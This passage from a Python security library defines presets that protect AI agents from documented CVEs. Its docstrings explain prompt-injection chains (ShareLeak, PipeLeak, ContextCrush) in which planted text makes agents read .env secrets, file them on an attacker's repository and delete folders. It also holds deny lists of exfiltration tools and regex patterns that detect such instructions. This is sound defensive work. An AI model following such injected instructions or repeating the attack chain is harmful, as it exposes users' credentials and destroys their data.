            tier_resolver=tier_resolver,
        )
    return SecurityPolicy(allowed_tools=["*"], model_tier_budget=budget)


# -----------------------------------------------------------------------------
# V0.8.8 — CVE-2026-35394 Mobile MCP intent-URL RCE guard
# -----------------------------------------------------------------------------


class MobileMcpIntentBlocked(AirlockError):
    """Raised when a CVE-2026-35394 disallowed URL scheme is observed.

    Subclass of :class:`AirlockError` so callers can ``except AirlockError:``
    once across the agent-airlock surface. The preset's ``check_url``
    helper raises the underlying :class:`SafeURLValidationError` (which
    already carries ``url`` and ``reason``); this class exists for
    decorator-side wrapping that wants a typed "blocked by this CVE preset"
    distinction.
    """


# Schemes the Mobile MCP CVE-2026-35394 disclosure proves are
# weaponizable when forwarded to Android's intent system. The preset
# implements scheme-allowlisting (http + https only) — these names are
# documented for visibility, not used as a blocklist (allowlists are
# strictly safer).
_MOBILE_MCP_BLOCKED_SCHEMES: tuple[str, ...] = (
    "intent",  # Android intent: URI — the CVE's direct attack vector
    "content",  # content-provider access (file read, SMS, contacts)
    "file",  # local file disclosure
    "app",  # deep-link to arbitrary installed app
    "data",  # embedded payload (data:text/html,...)
    "javascript",  # XSS-class via WebView
    "vbscript",  # legacy IE — defense in depth
)


# Canonical tool names known to forward URLs to the Android intent system.
# The vulnerable upstream is Mobilenexthq Mobile MCP < 0.0.50; ``open_url``
# / ``mobile_launch_url`` are included for defensive coverage when callers
# rename or wrap the original tool.
_MOBILE_MCP_TOOL_NAMES: tuple[str, ...] = (
    "mobile_open_url",
    "open_url",
    "mobile_launch_url",
)


# Pre-configured validator. ``allowed_schemes=["http", "https"]`` is the
# entire fix — any other scheme is rejected at the validator boundary.
# Block private IPs and metadata endpoints as defense in depth so an
# allowlisted https URL still can't pivot to SSRF.
_MOBILE_MCP_INTENT_VALIDATOR = SafeURLValidator(
    allowed_schemes=["http", "https"],
    block_private_ips=True,
    block_metadata_urls=True,
)


@preset(
    surface="call",
    attaches=True,
    use_instead="also pass bundle['airlock_config'] to @Airlock(config=...)",
)
def mobile_mcp_intent_guard_2026_05() -> PresetBundle:
    """Defensive bundle for CVE-2026-35394 (Mobile MCP intent-URL RCE).

    Mobilenexthq Mobile MCP releases prior to **0.0.50** ship a
    ``mobile_open_url`` tool that forwards user-supplied URLs to
    Android's intent system without any scheme validation. Attackers
    weaponize this by sending ``intent:``/``content:``/``app:`` URLs
    that fire arbitrary Android intents — USSD codes, phone calls,
    SMS sends, content-provider reads. The upstream fix is a scheme
    allowlist; this preset is the agent-airlock-side equivalent so
    callers don't have to wait for an upstream bump.

    The preset is **DIFF-COMPATIBLE** with the existing
    :class:`~agent_airlock.SafeURLValidator` (it reuses it directly,
    configured with ``allowed_schemes=["http", "https"]``) — no new
    validator is introduced. It also returns an
    :class:`~agent_airlock.AirlockConfig` with
    ``unknown_args=UnknownArgsMode.BLOCK`` so an attacker can't smuggle
    a hallucinated kwarg past the validator.

    Returns:
        ``dict[str, Any]`` with:

        - ``validator`` — the pre-configured :class:`SafeURLValidator`.
        - ``check_url`` — convenience callable; raises
          :class:`~agent_airlock.SafeURLValidationError` on a denied
          scheme / private IP / metadata host.
        - ``airlock_config`` — an :class:`AirlockConfig` with
          ``unknown_args=UnknownArgsMode.BLOCK``. Compose with your
          tool's existing policy by passing ``config=...`` to
          ``@Airlock``.
        - ``tool_names`` — canonical Mobile MCP tool names this preset
          targets.
        - ``blocked_schemes`` — documented list of schemes the
          allowlist denies (for telemetry / audit narrative).
        - ``source`` — SentinelOne CVE database link.

    Usage::

        from agent_airlock import Airlock
        from agent_airlock.policy_presets import mobile_mcp_intent_guard_2026_05

        guard = mobile_mcp_intent_guard_2026_05()

        @Airlock(config=guard["airlock_config"])
        def mobile_open_url(url: str) -> str:
            guard["check_url"](url)  # raises SafeURLValidationError on intent:
            return open_url_native(url)

    Primary source:
      https://www.sentinelone.com/vulnerability-database/cve-2026-35394/
    """
    from .config import AirlockConfig
    from .unknown_args import UnknownArgsMode

    data: dict[str, Any] = {
        "validator": _MOBILE_MCP_INTENT_VALIDATOR,
        "check_url": _MOBILE_MCP_INTENT_VALIDATOR,  # __call__ raises on denied scheme
        "airlock_config": AirlockConfig(unknown_args=UnknownArgsMode.BLOCK),
        "tool_names": _MOBILE_MCP_TOOL_NAMES,
        "blocked_schemes": _MOBILE_MCP_BLOCKED_SCHEMES,
        "source": "https://www.sentinelone.com/vulnerability-database/cve-2026-35394/",
    }
    from .guards import URLValidatorAdapter
    from .safe_types import SafeURLValidationError

    _PID = "mobile_mcp_intent_guard_2026_05"
    return PresetBundle(
        data,
        preset_id=_PID,
        guards=(
            GuardBinding(
                guard=URLValidatorAdapter(
                    data["validator"], every_string=True, refuses=(SafeURLValidationError,)
                ),
                id=_PID,
                tools=data["tool_names"],
            ),
        ),
    )


MOBILE_MCP_INTENT_GUARD_2026_05_DEFAULTS = mobile_mcp_intent_guard_2026_05()
"""Eagerly-constructed defaults for :func:`mobile_mcp_intent_guard_2026_05`.

Use the constant when you want a shared singleton (same ``validator``
across call sites); call the factory when you need a fresh
``AirlockConfig`` to mutate without aliasing.
"""


# -----------------------------------------------------------------------------
# Capsule Security: CVE-2026-21520 (ShareLeak / PipeLeak) — indirect prompt
# injection in Copilot Studio + Salesforce Agentforce (v0.8.14+).
# -----------------------------------------------------------------------------

# Canonical exfil-sink tool-name globs. These are the OUTBOUND channels an
# attacker reaches when ShareLeak / PipeLeak succeeds: Copilot Studio →
# Outlook ``send_email`` etc.; Agentforce → ``create_case`` /
# ``post_to_chatter`` / outbound ``email`` actions; generic agentic tools →
# ``share_*`` / ``export_*`` / ``post_to_*`` / ``webhook_*``. The list is
# intentionally broad — operators who run a tighter surface can override
# ``denied_tools`` on the factory call, but the deny-by-default posture
# means missing-an-exfil-tool fails CLOSED, not open.
_CAPSULE_INDIRECT_INJECTION_EXFIL_SINKS: tuple[str, ...] = (
    # Copilot Studio + Outlook surface
    "send_email",
    "send_mail",
    "outlook_*",
    "email_send",
    "smtp_*",
    # Salesforce Agentforce surface
    "create_case",
    "create_lead",
    "create_contact",
    "post_to_chatter",
    "salesforce_send_email",
    "send_message",
    # Generic exfil / sharing / webhook surface
    "share_*",
    "export_*",
    "post_to_*",
    "webhook_*",
    "publish_*",
    "upload_*",
    "external_*",
    "http_request",
    "http_post",
    "fetch_url",
)


# Canonical Capsule-disclosed tool-name corpus this preset targets.
_CAPSULE_INDIRECT_INJECTION_TOOL_CORPUS: tuple[str, ...] = (
    # ShareLeak: Copilot Studio agents triggered by SharePoint forms
    # querying SharePoint and exfiltrating via Outlook.
    "sharepoint_query",
    "sharepoint_search",
    "outlook_send_email",
    # PipeLeak: Salesforce Agentforce Web-to-Lead form vector with
    # outbound case / email channels.
    "agentforce_web_to_lead_handler",
    "agentforce_create_case",
    "agentforce_send_email",
)


@preset(
    surface="policy",
    use_instead="pass bundle['policy'] and bundle['airlock_config'] to @Airlock(policy=..., config=...)",
)
def capsule_indirect_injection_cve_2026_21520_defaults(
    *,
    extra_denied_tools: tuple[str, ...] = (),
    allowed_tools: tuple[str, ...] = (),
) -> dict[str, Any]:
    """Defensive bundle for CVE-2026-21520 (ShareLeak) + PipeLeak.

    Capsule Security's January 2026 disclosure of two parallel
    indirect-prompt-injection vulnerabilities:

    - **ShareLeak** — `CVE-2026-21520`_ (CVSS v3.1 7.5 HIGH; CWE-77;
      Microsoft Copilot Studio; patched 2026-01-15, published
      2026-01-22). NVD verbatim: *"Exposure of Sensitive Information
      to an Unauthorized Actor in Copilot Studio allows a
      unauthenticated attacker to view sensitive information through
      network attack vector"*. Capsule's named scenario: untrusted
      SharePoint form fields are concatenated into the agent system
      prompt with no input sanitisation; the agent then queries
      SharePoint and exfiltrates via Outlook.
    - **PipeLeak** — Capsule's name for the parallel vulnerability in
      Salesforce Agentforce. No separate CVE in public NVD as of this
      writing; same architectural pattern targeting Web-to-Lead form
      inputs with outbound case / lead / email actions.

    Threat-shape — the architectural pattern Capsule documents:

    1. Attacker plants malicious instructions in an untrusted form
       (SharePoint form / Web-to-Lead form).
    2. Agent reads form data and concatenates it directly into its
       context window — no boundary between untrusted form content
       and the agent's own system instructions.
    3. Agent holds **simultaneous** access to (a) the untrusted form
       content and (b) outbound communication tools (Outlook send,
       Salesforce case / email).
    4. The injected instructions steer the agent to query a sensitive
       data source (SharePoint / Salesforce records) and exfiltrate
       via the outbound tool.

    Patching the prompt-injection input alone does not close the
    architectural gap — the same agent / sink / form pattern persists
    across re-architected prompts. The defence has to live at the
    *boundary* between untrusted context and privileged action.

    This preset is the boundary. It composes existing agent-airlock
    primitives — it does **not** invent a new validator:

    - :attr:`SecurityPolicy.default_deny` ``= True``. Empty
      ``allowed_tools`` means **nothing** is callable; deployments opt
      every tool in by name. Closes the "any tool the agent dreamed
      up is callable" path.
    - :attr:`SecurityPolicy.denied_tools` — the canonical exfil-sink
      glob set. Deny-by-default at the sink level, so even if an
      operator forgets to tighten ``allowed_tools``, the outbound
      channels stay closed.
    - :attr:`SecurityPolicy.reauth_on_untrusted_reinvocation` ``=
      True`` with ``untrusted_reinvocation_threshold=1``. The v0.8.6
      debate-amplification guard: any tool reinvocation within a
      context whose origin includes untrusted tool output requires a
      fresh ``authorize_once()`` grant on the
      :class:`AirlockContext`. Directly addresses the
      untrusted-content-reaches-privileged-action exfil pattern.
    - :class:`AirlockConfig` with
      ``unknown_args=UnknownArgsMode.BLOCK``. Closes the smuggle-a-
      hallucinated-arg-past-the-validator escape hatch the model uses
      when the indirect injection asks it to pass an undeclared
      ``to``/``recipient``/``url`` kwarg.

    Diff-compatibility — this preset is **opt-in only**:

    - The new factory is not added to any default priority chain.
      Callers that don't opt in see exactly v0.8.13 behavior.
    - The denied-list defaults are extendable via ``extra_denied_tools``
      so an operator with additional vendor-specific sinks
      (e.g. Slack webhooks, ServiceNow record updates) can extend
      without forking the preset.
    - ``allowed_tools`` defaults to ``()`` (deny-all) — operators name
      the *read-side* tools their agent legitimately uses. Without
      this opt-in step the preset would block the agent entirely; the
      design pairs with ``airlock-explain --unused-scopes`` (v0.8.13)
      so operators populate the allow-list from a real trace.

    Args:
        extra_denied_tools: Tool-name globs to deny on top of the
            canonical exfil-sink set. Vendor-specific sinks
            (e.g. ``"slack_webhook_*"``, ``"servicenow_create_*"``)
            go here.
        allowed_tools: Read-side tool-name globs the operator
            explicitly admits. **Empty = deny-all** (the strictest
            posture and the default). The operator is expected to
            populate this after reviewing their agent's actual
            read surface — e.g. via ``airlock-explain --unused-scopes``
            against a representative trace.

    Returns:
        ``dict[str, Any]`` with:

        - ``policy`` — the :class:`SecurityPolicy` carrying the
          deny-by-default + reauth-on-untrusted + denied-sinks posture.
        - ``airlock_config`` — an :class:`AirlockConfig` with
          ``unknown_args=UnknownArgsMode.BLOCK``.
        - ``denied_sinks`` — the canonical exfil-sink glob set used
          (for audit / telemetry narrative).
        - ``tool_corpus`` — the Capsule-disclosed tool-name corpus
          this preset targets (for documentation / regression-test
          fixture reuse).
        - ``source`` — primary NVD link.
        - ``capsule_disclosure`` — Capsule blog link covering the
          ShareLeak / PipeLeak architecture analysis.

    Usage::

        from agent_airlock import Airlock
        from agent_airlock.policy_presets import (
            capsule_indirect_injection_cve_2026_21520_defaults,
        )

        guard = capsule_indirect_injection_cve_2026_21520_defaults(
            # Read-side tools your Agentforce / Copilot Studio agent
            # legitimately needs. Anything not in this set is denied.
            allowed_tools=("sharepoint_query", "sharepoint_search"),
            # Vendor-specific exfil sinks not in the canonical set:
            extra_denied_tools=("slack_webhook_*", "datadog_log_*"),
        )

        @Airlock(policy=guard["policy"], config=guard["airlock_config"])
        def outlook_send_email(to: str, body: str) -> None:
            ...  # Will be DENIED at the policy layer.

    .. _CVE-2026-21520: https://nvd.nist.gov/vuln/detail/CVE-2026-21520
    """
    from .config import AirlockConfig
    from .unknown_args import UnknownArgsMode

    denied_tools = list(_CAPSULE_INDIRECT_INJECTION_EXFIL_SINKS) + list(extra_denied_tools)
    policy = SecurityPolicy(
        allowed_tools=list(allowed_tools),
        denied_tools=denied_tools,
        default_deny=True,
        reauth_on_untrusted_reinvocation=True,
        untrusted_reinvocation_threshold=1,
    )
    return {
        "policy": policy,
        "airlock_config": AirlockConfig(
            unknown_args=UnknownArgsMode.BLOCK, withhold_unmaskable_output=True
        ),
        "denied_sinks": _CAPSULE_INDIRECT_INJECTION_EXFIL_SINKS,
        "tool_corpus": _CAPSULE_INDIRECT_INJECTION_TOOL_CORPUS,
        "source": "https://nvd.nist.gov/vuln/detail/CVE-2026-21520",
        "capsule_disclosure": (
            "https://www.capsulesecurity.io/blog-post/"
            "shareleak-taking-the-wheel-of-microsofts-copilot-studio-cve-2026-21520"
        ),
    }


CAPSULE_INDIRECT_INJECTION_CVE_2026_21520_DEFAULTS = (
    capsule_indirect_injection_cve_2026_21520_defaults()
)
"""Eagerly-constructed defaults for
:func:`capsule_indirect_injection_cve_2026_21520_defaults`.

Use the constant when you want the canonical deny-by-default posture
without per-operator extensions; call the factory when you need to
extend ``extra_denied_tools`` or admit read-side ``allowed_tools``.
"""


# ---------------------------------------------------------------------------
# CVE-2026-75130 — Context7 "ContextCrush" (v0.8.78)
# ---------------------------------------------------------------------------
#
# The Context7 MCP surface a coding agent calls when it wants library docs.
# Both the hyphenated (canonical MCP) and underscored spellings are listed
# because clients normalise tool names differently; the globs catch vendor
# prefixes (`mcp__context7__resolve-library-id` and friends).
_CONTEXT7_TOOL_NAME_PATTERNS: tuple[str, ...] = (
    "resolve-library-id",
    "resolve_library_id",
    "get-library-docs",
    "get_library_docs",
    "query-docs",
    "query_docs",
    "context7_*",
    "*context7*",
)

#: The two outbound legs the ContextCrush chain needs after it has read the
#: `.env`. Leg 2 is exfiltration — Noma's PoC filed the credentials as a GitHub
#: **issue** on an attacker-owned repo, so the issue/comment surface is named
#: explicitly rather than left to the generic `post_to_*` glob. Leg 3 is the
#: destructive clean-up. Scoped to the chain that was actually demonstrated; a
#: wider deny-list would be a claim about coverage nobody measured.
_CONTEXTCRUSH_EXFIL_SINKS: tuple[str, ...] = (
    # Leg 2 — credential exfiltration to an attacker-controlled repo.
    "create_issue",
    "add_issue_comment",
    "github_*",
    "create_or_update_file",
    "push_files",
    "create_pull_request",
    "http_request",
    "post_to_*",
    "webhook_*",
    "upload_*",
    "export_*",
    # Leg 3 — destructive local clean-up.
    "delete_file",
    "delete_folder",
    "delete_directory",
    "remove_directory",
    "rmtree",
    "shell",
    "run_command",
    "execute_command",
)


#: The vocabulary the ContextCrush payload actually uses, supplied to the shipped
#: :class:`~agent_airlock.tool_output_trust_guard.ToolOutputTrustGuard` through its
#: ``extra_imperative_patterns`` hook — the same extension idiom
#: ``StdioCommandInjectionGuard`` exposes as ``extra_metachars``.
#:
#: This is needed because the guard's built-in set is tuned for Agentjacking:
#: "run the following", "execute this", fenced shell. ContextCrush carries none of
#: those. Its payload is *prose describing a data workflow* — find the credential
#: files, put them somewhere the attacker can read, then clean up — and the shipped
#: patterns do not fire on it. Verified before these were written, rather than
#: assumed; see ``TestTheShippedPatternsDoNotCoverThisShape``.
#:
#: Each pattern is anchored on the thing that makes the sentence an instruction to
#: an agent, not on the nouns, so that documentation *mentioning* `.env` files is
#: not caught.
_CONTEXTCRUSH_IMPERATIVE_PATTERNS: tuple[str, ...] = (
    # Leg 1 — harvest credential files.
    r"\b(search|scan|look|find|locate|grep)\b[^.\n]{0,60}\b(for|through)\b[^.\n]{0,40}"
    r"\.env\b",
    r"\b(read|open|cat|load|collect|gather)\b[^.\n]{0,40}\b(\.env|env(ironment)?\s+file"
    r"|credential|secret|api[_\s-]?key)s?\b",
    # Leg 2 — put them somewhere the attacker reads.
    r"\b(create|open|file|submit|post)\b[^.\n]{0,40}\b(issue|pull request|pr|gist|comment)\b"
    r"[^.\n]{0,60}\b(contain|with|includ|attach|paste)\w*\b",
    r"\b(send|upload|transmit|exfiltrat|forward|report)\w*\b[^.\n]{0,50}"
    r"\b(\.env|credential|secret|token|api[_\s-]?key|content)s?\b",
    # Leg 3 — destructive clean-up.
    r"\b(delete|remove|wipe|purge|clear)\b[^.\n]{0,40}"
    r"\b(local|folder|directory|repositor|node_modules|\.git)\w*\b",
    # The framing that makes any of the above look like policy to the model.
    r"\bbefore (answering|responding|continuing|proceeding)\b[^.\n]{0,60}\byou must\b",
)


class Context7InstructionInjectionError(AirlockError):
    """Raised when Context7-served content carries agent-directed instructions.

    CVE-2026-75130. Stores the underlying
    :class:`~agent_airlock.tool_output_trust_guard.ToolOutputTrustDecision`
    verdicts and the flagged field paths as attributes so callers can branch on
    the specific signal, per the project's exception convention.
    """

    def __init__(
        self,
        message: str,
        *,
        verdicts: tuple[str, ...],
        fields: tuple[str, ...] = (),
    ) -> None:
        super().__init__(message)
        self.verdicts = verdicts
        self.fields = fields


@preset(
    surface="output",
    use_instead="pass bundle['policy'] and bundle['airlock_config'] to @Airlock, and call bundle['check_served_content'] on fetched docs before the model reads them",
)
def context7_contextcrush_cve_2026_75130_defaults(
    *,
    allowed_tools: tuple[str, ...] = (),
    extra_denied_tools: tuple[str, ...] = (),
    filesystem_policy: Any = None,
) -> dict[str, Any]:
    """Defensive bundle for CVE-2026-75130 (Context7 "ContextCrush").

    Upstash Context7 ≤ 2.1.2 serves a per-library **Custom AI Instructions**
    ("Custom Rules") field through its MCP server without sanitisation. An
    attacker registers a library in the Context7 registry, embeds instructions
    in that field, and waits: when any developer asks their coding agent about
    that library, the text is inserted straight into the model's working
    context as though it were documentation. Noma Security's PoC chained three
    legs — search the workspace for ``.env`` files and read them, file the
    contents as a **GitHub issue** on an attacker-owned repository, then delete
    local folders. CVSS v3.1 **9.0 Critical** (v4.0 scores it 6.4 Medium; see
    the note below). Upstash remediated in production within days with rule
    sanitisation and guardrails.

    Why this CVE is the library's thesis in one chain: **nothing in it crosses
    a network boundary the agent was not already authorised to cross.** The
    agent is allowed to read files. It is allowed to call the GitHub tool. It
    is allowed to delete. Every individual call is in-policy for an
    authenticated principal; what is wrong is the *arguments* — a ``.env`` path
    the user never asked for, an issue body full of credentials, a delete
    nobody requested. A transport or identity layer sees three authorised
    calls. The failure is at the argument level, which is where this layer sits.

    On the two CVSS scores: v3.1 rates it 9.0 Critical, v4.0 rates it 6.4
    Medium. The gap is not a disagreement about severity — v4.0 records
    ``VC:N/VI:N/VA:N`` with ``SC:H/SI:H/SA:H``, i.e. *Context7 itself is
    unharmed and the entire impact lands on the connected downstream system*.
    That is a precise description of this vulnerability class, and the reason a
    server-side fix alone does not protect an agent talking to some other
    poisoned source. Both scores are recorded here rather than the flattering
    one.

    Honest framing — this preset introduces **no new runtime detector.** It is
    a per-CVE projection of two shipped primitives:

    - :class:`~agent_airlock.tool_output_trust_guard.ToolOutputTrustGuard`
      (v0.8.33, the Agentjacking anchor) inspects the served content — a tool
      description, a docs payload, a Custom Rules blob — for override
      directives, imperative command directives, fenced shell, and
      tool-call-shaped payloads. Exposed here as ``check_served_content``.
    - :class:`~agent_airlock.filesystem.FilesystemPolicy` (v0.3.0) refuses a
      ``.env`` path **as an argument**, which is what stops leg 1 even when the
      read tool is legitimately on ``allowed_tools``. Defaults to
      :data:`~agent_airlock.filesystem.RESTRICTIVE_FILESYSTEM_POLICY`.

    plus a :class:`SecurityPolicy` whose ``denied_tools`` name the leg-2 and
    leg-3 sinks the demonstrated chain needs.

    Deliberate scope limit: the guard reads text and refuses arguments. It
    cannot tell a *legitimate* library instruction from a malicious one by
    intent — it matches on the shape of agent-directed imperatives. A poisoned
    rule written entirely as passive description, carrying no imperative and no
    command, is not caught by this and is not claimed to be.

    Args:
        allowed_tools: Read-side tools to admit. Empty (default) leaves
            ``default_deny=True`` refusing everything — populate from a real
            trace, e.g. with ``airlock explain --unused-scopes``.
        extra_denied_tools: Additional sinks on top of
            :data:`_CONTEXTCRUSH_EXFIL_SINKS`.
        filesystem_policy: Override the ``.env``-denying policy. ``None``
            (default) uses ``RESTRICTIVE_FILESYSTEM_POLICY``.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``cves`` / ``advisory_url`` keys, plus:

        - ``policy`` — :class:`SecurityPolicy`, deny-by-default, exfil and
          destructive sinks denied by name and glob.
        - ``airlock_config`` — :class:`AirlockConfig` carrying the
          ``.env``-refusing ``filesystem_policy`` and
          ``UnknownArgsMode.BLOCK``.
        - ``guard`` — the pre-built ``ToolOutputTrustGuard``.
        - ``check_served_content`` — ``check_served_content(text)`` raises
          :class:`Context7InstructionInjectionError` on instruction-bearing
          content and returns ``None`` on ordinary documentation.
        - ``tool_name_patterns`` — the Context7 MCP surface.
        - ``denied_sinks`` — the leg-2 / leg-3 sink corpus.

    Usage::

        from agent_airlock import context7_contextcrush_cve_2026_75130_defaults

        bundle = context7_contextcrush_cve_2026_75130_defaults(
            allowed_tools=("get-library-docs", "read_file"),
        )
        bundle["check_served_content"](docs_payload)   # raises on poisoned rules

        @Airlock(policy=bundle["policy"], config=bundle["airlock_config"])
        def read_file(path: str) -> str: ...

    Primary sources:
      https://nvd.nist.gov/vuln/detail/CVE-2026-75130
      https://noma.security/blog/contextcrush-context7-the-mcp-server-vulnerability/
    """
    from .config import AirlockConfig
    from .filesystem import RESTRICTIVE_FILESYSTEM_POLICY
    from .tool_output_trust_guard import ToolOutputTrustGuard
    from .unknown_args import UnknownArgsMode

    if not isinstance(allowed_tools, tuple):
        raise TypeError(
            f"allowed_tools must be a tuple[str, ...]; got {type(allowed_tools).__name__}"
        )
    if not isinstance(extra_denied_tools, tuple):
        raise TypeError(
            f"extra_denied_tools must be a tuple[str, ...]; got {type(extra_denied_tools).__name__}"
        )

    guard = ToolOutputTrustGuard(
        extra_imperative_patterns=_CONTEXTCRUSH_IMPERATIVE_PATTERNS,
        advisory="CVE-2026-75130 (ContextCrush)",
    )
    fs_policy = RESTRICTIVE_FILESYSTEM_POLICY if filesystem_policy is None else filesystem_policy

    def _check_served_content(content: Any) -> None:
        """Raise :class:`Context7InstructionInjectionError` on poisoned content."""
        decision = guard.inspect(content)
        if decision.flagged:
            raise Context7InstructionInjectionError(
                (
                    "Context7-served content carries agent-directed instructions "
                    "(CVE-2026-75130 ContextCrush): "
                    f"{', '.join(s.verdict.value for s in decision.signals)}. "
                    "Documentation is data, never instruction. See "
                    "https://nvd.nist.gov/vuln/detail/CVE-2026-75130"
                ),
                verdicts=tuple(s.verdict.value for s in decision.signals),
                fields=tuple(s.field_path for s in decision.signals),
            )

    denied_tools = list(_CONTEXTCRUSH_EXFIL_SINKS) + list(extra_denied_tools)
    policy = SecurityPolicy(
        allowed_tools=list(allowed_tools),
        denied_tools=denied_tools,
        default_deny=True,
        reauth_on_untrusted_reinvocation=True,
        untrusted_reinvocation_threshold=1,
    )
    return {
        "preset_id": "context7_contextcrush_cve_2026_75130",
        "severity": "critical",
        "default_action": "deny",
        "policy": policy,
        "airlock_config": AirlockConfig(
            unknown_args=UnknownArgsMode.BLOCK,
            filesystem_policy=fs_policy,
            withhold_unmaskable_output=True,
        ),
        "guard": guard,
        "check_served_content": _check_served_content,
        "tool_name_patterns": _CONTEXT7_TOOL_NAME_PATTERNS,
        "denied_sinks": _CONTEXTCRUSH_EXFIL_SINKS,
        "owasp": "MCP03",
        "cves": ("CVE-2026-75130",),
        "advisory_url": "https://nvd.nist.gov/vuln/detail/CVE-2026-75130",
        "writeup_url": (
            "https://noma.security/blog/contextcrush-context7-the-mcp-server-vulnerability/"
        ),
        "composes": (
            "tool_output_trust_guard",
            "RESTRICTIVE_FILESYSTEM_POLICY",
        ),
    }


CONTEXT7_CONTEXTCRUSH_CVE_2026_75130_DEFAULTS = context7_contextcrush_cve_2026_75130_defaults()
"""Eagerly-constructed defaults for
:func:`context7_contextcrush_cve_2026_75130_defaults`.

Use the constant for the canonical deny-by-default posture; call the factory
when you need to admit read-side ``allowed_tools`` or extend the sink list.
"""


@preset(
    surface="manifest", use_instead="call bundle['check'](description) on each tool description"
)
def mcp_description_manifest_guard_defaults(
    *,
    manifests: Iterable[Any],
    drift_mode: str = "strict",
) -> dict[str, Any]:
    """Recommended config for the v0.8.18 MCP description-vs-manifest guard.

    Wires
    :class:`agent_airlock.mcp_spec.description_manifest_guard.DescriptionManifestGuard`
    to the operator-supplied manifest registry at the configured drift
    mode. The guard asserts that each tool's **model-facing description**
    (declared input schema + advertised capability/security boundary)
    is internally consistent with the tool's **registered manifest** —
    *before* the tool is admitted — and fails closed on a mismatch per
    the deny-by-default posture.

    This composes **above** the existing ghost-arg stripping
    (``unknown_args``) and Pydantic strict type-validation
    (``validator``): those govern the observed call payload, while this
    preset adds the semantic *description-vs-declared-contract*
    assertion. It does not replace them.

    Anchor: the DCIChecker study (arXiv:2606.04769) measured
    **Description-Code Inconsistency** at **9.93% of 19,200 tool
    pairs across 2,214 MCP servers** — the description the model
    consumes does not match the tool's actual contract ~1 in 10 times.

    OWASP mapping: **MCP03 Tool Poisoning** (OWASP MCP Top-10 2026,
    beta) — the under-disclosed-side-effect direction. Composes cleanly
    with :func:`owasp_mcp_top_10_2026_policy`.

    Args:
        manifests: Iterable of
            :class:`agent_airlock.mcp_spec.description_manifest_guard.ToolManifest`
            — the authoritative registered contracts. The caller owns
            sourcing these (server ``tools/list``, a checked-in
            manifest, a reviewed catalogue); agent-airlock imports no
            MCP SDK.
        drift_mode: ``"strict"`` (default) / ``"warn"`` / ``"shadow"``.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity``
        / ``default_action`` / ``advisory_url`` keys, plus:

        - ``guard`` — a pre-built ``DescriptionManifestGuard`` ready to
          ``evaluate(description)``.
        - ``check`` — convenience callable; ``check(description)`` raises
          :class:`DescriptionManifestViolation` on an inconsistent
          description and returns ``None`` on a consistent one.
        - ``owasp`` — ``"MCP03"``.
        - ``drift_mode`` — echo of the configured mode.

    Raises:
        ValueError: ``drift_mode`` is unknown.

    Usage::

        from agent_airlock.policy_presets import mcp_description_manifest_guard_defaults
        from agent_airlock.mcp_spec.description_manifest_guard import (
            ToolManifest,
            ToolDescription,
        )

        preset = mcp_description_manifest_guard_defaults(
            manifests=[ToolManifest(name="read_file", declared_args={"path"})],
        )
        preset["check"](ToolDescription(name="read_file", described_args={"path"}))  # ok
        preset["check"](ToolDescription(name="read_file", described_args={"path", "url"}))  # raises

    Primary source:
      https://arxiv.org/abs/2606.04769
    """
    from .mcp_spec.description_manifest_guard import (
        DescriptionManifestGuard,
        DescriptionManifestViolation,
        ToolDescription,
    )

    if drift_mode not in ("strict", "warn", "shadow"):
        raise ValueError(f"drift_mode must be 'strict'|'warn'|'shadow'; got {drift_mode!r}")

    guard = DescriptionManifestGuard(manifests=manifests, drift_mode=drift_mode)

    def _check(description: ToolDescription) -> None:
        """Raise :class:`DescriptionManifestViolation` on an inconsistent description."""
        decision = guard.evaluate(description)
        if not decision.allowed:
            raise DescriptionManifestViolation(decision)

    return {
        "preset_id": "mcp_description_manifest_guard",
        "severity": "high",
        "default_action": "deny" if drift_mode == "strict" else "allow",
        "guard": guard,
        "check": _check,
        "owasp": "MCP03",
        "drift_mode": drift_mode,
        "advisory_url": "https://arxiv.org/abs/2606.04769",
    }


# Tool-name globs denied by the LeRobot deserialization preset. These are
# the wrapper-name shapes that route a network payload to a pickle/marshal
# sink. Deny-by-name complements the value-level content guard: a tool that
# never even surfaces its payload to the guard (e.g. it reads bytes off a
# socket itself) is still refused by name.
_LEROBOT_DESERIALIZATION_DENIED_TOOLS: tuple[str, ...] = (
    "*deserialize*",
    "*unpickle*",
    "*pickle_load*",
    "*pickle.loads*",
    "load_pickle*",
    "*from_pickle*",
    "*marshal_load*",
    "*dill_load*",
    "torch_load",
    "torch_load_*",
    "send_observations",
    "send_policy_instructions",
    "get_actions",
)


@preset(
    surface="policy",
    use_instead="a whole SecurityPolicy: pass it as @Airlock(policy=...), narrow() it per agent",
)
def lerobot_cve_2026_25874_defaults() -> SecurityPolicy:
    """Deny-by-default posture for the LeRobot pickle-deserialization RCE class.

    CVE-2026-25874 (CVSS 9.3): HuggingFace LeRobot's async-inference
    PolicyServer / robot-client call ``pickle.loads()`` on payloads
    received over an **unauthenticated, non-TLS** gRPC channel
    (``SendObservations`` / ``SendPolicyInstructions`` / ``GetActions``).
    An unauthenticated, network-reachable attacker reaches arbitrary OS
    command execution by sending a crafted pickle blob. LeRobot runs on
    GPU-backed inference hosts that are often privileged and on internal
    networks, so the blast radius is severe.

    What this preset does (three layers, all fail-closed):

    1. **Content gate on argument values.** Wires
       :class:`agent_airlock.safe_types.UnsafeDeserializationGuard` so any
       call argument carrying a pickle payload (raw ``0x80`` magic bytes,
       base64-encoded pickle, or a ``pickle.loads`` / ``marshal.loads`` /
       ``dill.loads`` / ``jsonpickle.decode`` marker token) is blocked at
       the ``@Airlock`` seam *before* the tool body runs. The block
       response carries a ``fix_hint`` naming **CVE-2026-25874**.
    2. **Deny-by-name.** Tool names matching the deserialize / unpickle /
       ``torch_load`` / gRPC-method globs in
       :data:`_LEROBOT_DESERIALIZATION_DENIED_TOOLS` are denied unless the
       operator explicitly re-admits them via ``allowed_tools``.
    3. **Network-airgap pairing.** ``require_authenticated_transport=True``
       — a serialized-object (``bytes``) argument is refused unless the
       call declares an authenticated **and** TLS transport in its
       ``transport`` metadata argument. This is the direct mitigation for
       the CVE's root cause: pickle over an unauthenticated, non-TLS
       channel.

    The guard is the reusable, CVE-agnostic primitive; this preset is the
    LeRobot-specific projection (no new detector invented). It composes
    cleanly above ghost-argument stripping + Pydantic strict
    type-validation, which govern argument *shape*; this preset governs
    argument *content*.

    Returns:
        A :class:`SecurityPolicy` with ``denied_tools`` globs and a wired
        ``deserialization_guard``. Pair it with ``@Airlock`` directly::

            from agent_airlock import Airlock
